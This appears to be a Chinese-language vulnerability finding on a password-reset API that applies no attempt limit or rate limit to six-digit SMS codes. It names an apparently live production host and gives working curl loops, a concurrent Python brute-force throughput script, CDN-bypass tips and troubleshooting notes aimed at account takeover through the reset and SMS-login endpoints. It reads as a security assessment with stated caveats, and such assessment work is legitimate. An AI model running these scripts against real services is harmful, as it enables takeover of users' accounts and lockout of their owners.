# 找回口令接口 6 位短信 OTP 校验无尝试次数上限 / 无限速 / 无锁定 —— 在线穷举空间 10^6

## 前置条件 / 适用面
- 目标为自研 Java/Spring 风格 JSON 认证服务，路径 `/app/auth/sms/send` 与 `/app/auth/reset-password`（同类"手机号找回密码"实现可直接套用该方法论）。
- **无需任何凭据 / Cookie / Authorization**，只需要一个手机号（可自造号段）。
- 验证「无尝试上限」本身**不需要**真实有效 OTP：用任意错误 code 打即可。若要走完"命中→改密"闭环，才需要一条当前有效的 OTP 记录。
- 必须直连（`--noproxy '*'` / `trust_env=False`）；走 MITM 代理会引入抖动，废掉吞吐判据。

## 原理
`reset-password` 的校验顺序是 **code 先于 phone/password**，而对 code 只做「与存储值比较」：
- 错误 code 一律 `401 / {"code":401,"message":"Invalid verification code","data":null}`（88B），
- 不累加失败计数、不锁号、不返回 429/2004、不变更分叉，
- 同一手机号的 `sms/send`（发码侧）却有 2 分钟级限速（第 2 次即 `2004 Too many requests`）——**限速机制存在，只是没覆盖校验侧**。

6 位纯数字（前端 `maxlength="6" inputmode="numeric"`）⇒ 空间 10^6。按实测吞吐上限穷举 ≈ 4~10 小时，分布式可线性放大；命中即 `code=200`，而 reset 成功即改密，等于任意手机号账号接管。`/app/auth/sms/login` 走同一套 OTP 校验，命中直接下发 accessToken。

## 复现步骤（全程零凭据）

```bash
H='https://web.ceopay.site'    # 或内部同源实例 http://<origin-ip>
J='Content-Type: application/json'
PH='9876531111'                # 自造测试号；单号发码 ≤2 次避免撞限速
```

### 0) 建立一条有效 OTP 记录（同时拿到发码侧限速的阳性基线）
```bash
curl -s --noproxy '*' -X POST "$H/app/auth/sms/send" -H "$J" -d "{\"phone\":\"$PH\"}"
# → {"code":200,"message":"success","data":null}

curl -s --noproxy '*' -X POST "$H/app/auth/sms/send" -H "$J" -d "{\"phone\":\"$PH\"}"
# → {"code":2004,"message":"Too many requests, please try again in 2 minutes"}   ← 阳性对照：限速真实存在，但不覆盖校验侧
```

### 1) 阴性主判据：同号连发 N 个不同错误 code，看是否出现任何阻抗
```bash
for i in $(seq 1 40); do
  curl -s --noproxy '*' -X POST "$H/app/auth/reset-password" -H "$J" \
    -d "{\"phone\":\"$PH\",\"code\":\"$(printf '%06d' $((500000+i)))\",\"password\":\"Test!2345\"}" \
    -o /dev/null -w '%{http_code} '
done; echo
# → 40 发全 401、全同形 88B「Invalid verification code」，无 429 / 无 2004 / 无 403 / 无锁定
```

### 2) 并发探吞吐上限（判「无限速」的关键，串行会被误读成"有延迟"）
```bash
python3 - "$H" "$PH" <<'PY'
import sys, json, concurrent.futures, urllib.request
H, PH = sys.argv[1], sys.argv[2]
def one(i):
    body = json.dumps({"phone":PH,"code":"%06d"%(400000+i),"password":"Test!2345"}).encode()
    r = urllib.request.Request(H+"/app/auth/reset-password", body, {"Content-Type":"application/json"})
    op = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # trust_env=False 等价
    try:
        op.open(r, timeout=15); return "ok"
    except urllib.error.HTTPError as e: return e.read()[:200].decode(errors="replace")
    except Exception as e: return type(e).__name__
import time; t=time.time()
with concurrent.futures.ThreadPoolExecutor(20) as ex:
    res = list(ex.map(one, range(60)))
print("%d attempts in %.2fs = %.1f req/s" % (len(res), time.time()-t, len(res)/(time.time()-t)))
from collections import Counter; print(Counter(res))
PY
# 实测：内部实例 60 发 / 0.90s = 66.9 req/s；生产域（未绕 CF）15 线程 40 发 / 1.54s = 26.0 req/s
# → 全部同形 "Invalid verification code"，CF 边缘同样未对该接口限速 ⇒ 限速缺失在应用层，与 CDN 无关
```

### 3) 证明 code 校验确实在业务链上（而非被参数校验短路）
```bash
# 缺 code / code="" / code=null / code=数字 / 缺 password / 缺 phone / phone 为数字 —— 七种变体
# → 全部 401「Invalid verification code」(88B)，即 code 先于 phone/password 校验
# 但 code 传 ["123456"] 或 {"$ne":null} → {"code":5000,"message":"Internal server error"}（Jackson 反序列化异常被全局处理器吞掉），
#   属于未进入业务比较，不构成绕过。
```

## 判据汇总
| 现象 | 结论 |
|---|---|
| 同一手机号连发大量错误 code，全部 `401 Invalid verification code`，无 429/2004/403/锁定 | 校验侧无尝试上限、无限速 ⇒ 可在线穷举 |
| 发码侧第 2 次即 `2004 Too many requests ... 2 minutes` | 限速机制存在但**不覆盖校验侧**（阳性对照，必须做） |
| 出现 429 / 2004 / 403 / 文案分叉 / 号码被锁 | 该实例有限制，本结论不成立，改估阈值 |
| 并发吞吐 ~25~70 req/s 且无衰减 | 应用层无速率限制；若绕 CF 后吞吐显著上升，说明限制在边缘层 |

## 影响与可行性
- 6 位纯数字 ⇒ 10^6 组合。按实测 26~67 req/s，单目标全空间 ≈ **4.2~10.7 小时**；分布式线性放大。
- 命中一个有效 OTP = 成功改密（页面判据 `code===200` → "Password reset, please sign in"），即可接管任意手机号账号并改口令锁死原主。
- `/app/auth/sms/login` 同参数、同文案、同无限速，命中直接下发 accessToken（等同登录接管）。
- 实测 OTP 有效期 ≥120s；更长 TTL 未测定。

## 残余不确定性与定级理由（诚实声明）
1. 未测出「同一 OTP 累计 N 次失败后是否提前作废」。若服务端在第 N 次失败后使当前 OTP 失效，则即使无限速也无法靠穷举命中 —— 该点需持有并浪费一条真实 OTP 才能验证。故定 **medium**，不主张已接管账号。
2. 本轮未穷举出任何真实有效 OTP，未完成改密、未取得 token。
3. 若目标在 CF 上另配了针对该路径的 rate limiting 规则（本实例未配），并发步会先看到 429/403。

## 证伪条件
① 同号同 OTP 有效期内累计失败达到某阈值后开始返回 403/429/2004 或使 OTP 提前作废 ⇒「无尝试上限」不成立；② 失败 N 次后服务端作废当前 OTP ⇒ 无法在线枚举。

## 失败时的常见原因
- **全是 000 / TLS 错误 / 空回**：走了会改写响应的代理；改 `--noproxy '*'` 直连裸 IP 或源站。
- **全部 200 且提示 success**：确认 phone 是自己控制的测试号，别对真实用户发码。
- **全部 5000 Internal server error**：code 类型传错（数组/对象），Jackson 在业务前就抛了。
- **发码侧一开始就 2004**：该号已在冷却期，换号或等 2 分钟。
- **吞吐远低于预期**：串行 + 每次新建连接会被 TCP/TLS 握手吃掉；用连接复用 + 并发重测，别据串行结果断定有限速。